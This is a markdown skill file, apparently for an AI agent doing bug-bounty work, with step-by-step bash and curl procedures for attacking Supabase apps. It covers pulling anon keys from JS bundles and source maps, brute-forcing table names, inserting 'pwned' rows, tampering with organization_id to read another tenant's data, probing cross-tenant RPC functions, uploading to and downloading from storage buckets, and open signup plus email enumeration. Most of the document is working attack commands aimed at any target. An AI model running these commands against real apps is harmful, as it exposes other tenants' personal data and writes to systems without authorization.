---
name: supabase-hunting
description: "Hunt Supabase exposure — anon key discovery in JS bundles (eyJ...), REST table enumeration, Row Level Security (RLS) bypass via missing organization_id checks, RPC functions returning cross-tenant data, Storage bucket listing + unauthenticated upload/download, auth signUp/signIn with anon key, multi-tenant enumeration. Use when a JS bundle, .env, or APK reveals a Supabase URL (project.supabase.co) and anon key."
capability_id: supabase-hunting
doc_id: supabase-hunting
category: cloud
vuln_class: idor
impact_tier: 1
sources:
  - recon-skills/redteam/hunt-supabase
tags: [idor]
---

# Supabase Hunting

## Crown Jewel Targets

Supabase uses **Row Level Security (RLS)** for access control, but RLS policies are routinely misconfigured — especially in rapid-development stacks (Lovable.dev, Bolt.new, Cursor-built apps).

**Priority order:**
1. **RLS bypass via organization_id** — UPDATE checks `auth.uid()` matches row id but NOT `organization_id`; patch org context → cross-tenant data. **Critical.**
2. **Public tables via anon key** — REST endpoint returns table data when RLS is disabled or policies allow SELECT for `anon`. **Critical.**
3. **RPC functions returning global data** — `SECURITY DEFINER` RPC functions that omit `WHERE auth.uid() = ...` return all tenants' data. **High.**
4. **Storage bucket without RLS** — public listing, unauthenticated download, and unauthenticated upload. **High.**
5. **Open signUp** — anyone registers and receives a JWT, enabling authenticated probes. **High.**
6. **Multi-tenant pattern spread** — same broken RLS across multiple apps from the same developer. **Medium.**

> **Key pitfall:** The anon key itself is public by design — Supabase ships it to every browser. The bug is never "key is exposed"; the bug is always **RLS misconfiguration** that lets the anon key read or write data it should not.

---

## Procedure

### 1 — Discover the Supabase Project

Supabase projects are identified by: URL `https://[PROJECT_REF].supabase.co` and anon key starting with `eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9` (a JWT).

**Search JS bundles:**
```bash
# Download and grep JS assets
curl -sk "https://$TARGET" | grep -oP 'src="[^"]*\.js"' | cut -d'"' -f2 | while read js; do
  curl -sk "https://$TARGET$js" -o "/tmp/$(basename $js)"
done
grep -rPn 'https://[a-z0-9-]+\.supabase\.co' /tmp/*.js
grep -rPn 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9\.\S+' /tmp/*.js
grep -rPn 'supabaseUrl|SUPABASE_URL|supabaseKey|SUPABASE_ANON_KEY' /tmp/*.js
```

**Check exposed config files:**
```bash
curl -sk "https://$TARGET/.env" | grep -i "SUPABASE"
curl -sk "https://$TARGET/.env.production" | grep -i "SUPABASE"
curl -sk "https://$TARGET/config.js" | grep -i "supabase"
```

**Source maps:**
```bash
curl -sk "https://$TARGET" | grep -oP 'sourceMappingURL=[^\s"]+' | cut -d= -f2 | while read sm; do
  curl -sk "https://$TARGET$sm" | python3 -c "
import sys, json, re
try:
    data = json.load(sys.stdin)
    for src in data.get('sourcesContent', []) or []:
        for u in re.findall(r'https://[a-z0-9-]+\.supabase\.co', src or ''): print('URL:', u)
        for k in re.findall(r'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9\.\S{50,}', src or ''): print('KEY:', k)
except: pass"
done
```

### 2 — REST Table Enumeration

```bash
SUPABASE_URL="https://xxxxxxx.supabase.co"
ANON_KEY="eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..."

# Verify project and probe OpenAPI spec
curl -sk "$SUPABASE_URL/rest/v1/" -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY"
curl -sk "$SUPABASE_URL/rest/v1/?apikey=$ANON_KEY"

# Brute common table names
for table in users profiles user_profiles customers orders products messages posts \
             comments settings config api_keys tokens sessions accounts transactions \
             documents files uploads; do
  code=$(curl -sk -o /dev/null -w "%{http_code}" \
    "$SUPABASE_URL/rest/v1/$table?limit=1" \
    -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY")
  [ "$code" = "200" ] && echo "[+] PUBLIC TABLE: $table" && \
    curl -sk "$SUPABASE_URL/rest/v1/$table?limit=2" \
      -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY" | python3 -m json.tool | head -20
done

# Read all rows; try write
TABLE="profiles"
curl -sk "$SUPABASE_URL/rest/v1/$TABLE?select=*" \
  -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY"

# Try INSERT
curl -sk -X POST "$SUPABASE_URL/rest/v1/$TABLE" \
  -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY" \
  -H "Content-Type: application/json" -H "Prefer: return=minimal" \
  -d '{"test_column": "pwned"}'
# Clean up immediately after confirmation — DELETE the inserted row. Use a unique sentinel key; never overwrite existing data.
```

### 3 — RLS Bypass via Organization ID

The most common Supabase critical finding in multi-tenant apps:

```bash
# Step 1 — read your own profile
curl -sk "$SUPABASE_URL/rest/v1/profiles?id=eq.{MY_ID}" \
  -H "apikey: $ANON_KEY" -H "Authorization: Bearer $USER_JWT"

# Step 2 — patch organization_id to target org (RLS checks uid match, not org)
curl -sk -X PATCH "$SUPABASE_URL/rest/v1/profiles?id=eq.{MY_ID}" \
  -H "apikey: $ANON_KEY" -H "Authorization: Bearer $USER_JWT" \
  -H "Content-Type: application/json" \
  -d '{"organization_id":"TARGET_ORG_UUID"}'
# Clean up immediately after confirmation — restore the original organization_id with a second PATCH. Never overwrite another tenant's data.

# Step 3 — if HTTP 200, query target org data
curl -sk "$SUPABASE_URL/rest/v1/projects?organization_id=eq.TARGET_ORG_UUID" \
  -H "apikey: $ANON_KEY" -H "Authorization: Bearer $USER_JWT"
```

### 4 — RPC Cross-Tenant Data

```bash
# List available RPC functions
curl -sk "$SUPABASE_URL/rest/v1/rpc/" \
  -H "apikey: $ANON_KEY" -H "Authorization: Bearer $USER_JWT"

# Probe common names for SECURITY DEFINER functions with no org filter
for rpc in get_stats get_dashboard get_analytics get_metrics get_summary get_report; do
  response=$(curl -sk "$SUPABASE_URL/rest/v1/rpc/$rpc" \
    -H "apikey: $ANON_KEY" -H "Authorization: Bearer $USER_JWT" \
    -H "Content-Type: application/json" -d '{}')
  echo "$response" | python3 -c "import sys,json; json.load(sys.stdin); print('[+] RPC accessible: $rpc')" 2>/dev/null \
    && echo "$response" | python3 -m json.tool | head -20
done
```

### 5 — Storage Bucket Exploitation

```bash
# List buckets
curl -sk "$SUPABASE_URL/storage/v1/bucket" \
  -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY"

BUCKET="files"
# List objects
curl -sk "$SUPABASE_URL/storage/v1/object/list/$BUCKET" \
  -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY"

# Download
curl -sk "$SUPABASE_URL/storage/v1/object/public/$BUCKET/document.pdf" -o /tmp/leaked_file

# Upload (unauthenticated write = Critical)
curl -sk -X POST "$SUPABASE_URL/storage/v1/object/$BUCKET/test.txt" \
  -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY" \
  -H "Content-Type: text/plain" -d "pwned"
# Clean up immediately after confirmation — remove the uploaded object via DELETE /storage/v1/object/$BUCKET/test.txt. Use a unique sentinel key; never overwrite existing data.
```

### 6 — Auth SignUp / User Enumeration

```bash
# Open signUp — HTTP 200 with access_token = anyone can register
curl -sk -X POST "$SUPABASE_URL/auth/v1/signup" \
  -H "apikey: $ANON_KEY" -H "Content-Type: application/json" \
  -d '{"email":"attacker@evil.com","password":"TestPassword123!"}'

# Extract JWT from signup response for subsequent authenticated probes
ACCESS_TOKEN=$(curl -sk -X POST "$SUPABASE_URL/auth/v1/signup" \
  -H "apikey: $ANON_KEY" -H "Content-Type: application/json" \
  -d '{"email":"attacker2@evil.com","password":"TestPassword123!"}' \
  | python3 -c "import sys,json; print(json.load(sys.stdin).get('access_token','NONE'))")

# User enumeration: HTTP 422 = email already registered
for email in admin@$TARGET user@$TARGET info@$TARGET; do
  code=$(curl -sk -o /dev/null -w "%{http_code}" "$SUPABASE_URL/auth/v1/signup" \
    -H "apikey: $ANON_KEY" -H "Content-Type: application/json" \
    -d "{\"email\":\"$email\",\"password\":\"Test123!\"}")
  echo "$email: $code"  # 422 = existing user
done
```

---

## Pitfalls

- **Anon key is NOT a secret** — Supabase ships it to every browser client by design. Finding it in a JS bundle is not a vulnerability. The bug is always an RLS misconfiguration that lets the key access data it should not.
- **HTTP 401 on one table ≠ all tables protected** — probe every likely table name; RLS is configured per-table, and developers often forget tables.
- **RLS exists but is incomplete** — a policy may allow SELECT but forget to filter by `auth.uid()` or `organization_id`; test read, write, and update separately.
- **RPC functions bypass RLS** — functions declared `SECURITY DEFINER` run as the function owner and can bypass RLS entirely unless the author adds explicit filters.
- **Storage buckets have separate policies** — a table with correct RLS may still have storage buckets that are public; always check `/storage/v1/bucket`.
- **Organization_id IDOR requires an authenticated user** — you must first complete signUp/signIn to get a `$USER_JWT` before testing the org-id patch.
- **Multi-tenant apps share the same Supabase project** — one broken RLS policy affects every tenant; confirm with at least two distinct org IDs.

---

## Verification

| Finding | Severity | Verification step |
|---|---|---|
| Anon key grants SELECT on PII tables | Critical | Dump >0 real rows; screenshot response with PII fields |
| Anon key grants INSERT / UPDATE / DELETE | Critical | HTTP 200/201 on write; verify row created in a subsequent GET |
| RLS bypass via org_id tampering | Critical | Confirm you see another org's projects/data after PATCH |
| RPC returns cross-org data | High | Response contains records with multiple distinct org IDs |
| Storage bucket public list + download | High | HTTP 200 on `/storage/v1/object/list/<bucket>` + download a real file |
| Storage bucket unauthenticated upload | Critical | HTTP 200 with returned `Key`; verify file retrievable publicly |
| Open signUp | High | HTTP 200 with `access_token` for a freshly created test email |
| Email enumeration via signUp | Low | HTTP 422 with "already registered" for known emails |

Run the 7-Question Gate (`/validate`) before promoting any finding to a report.
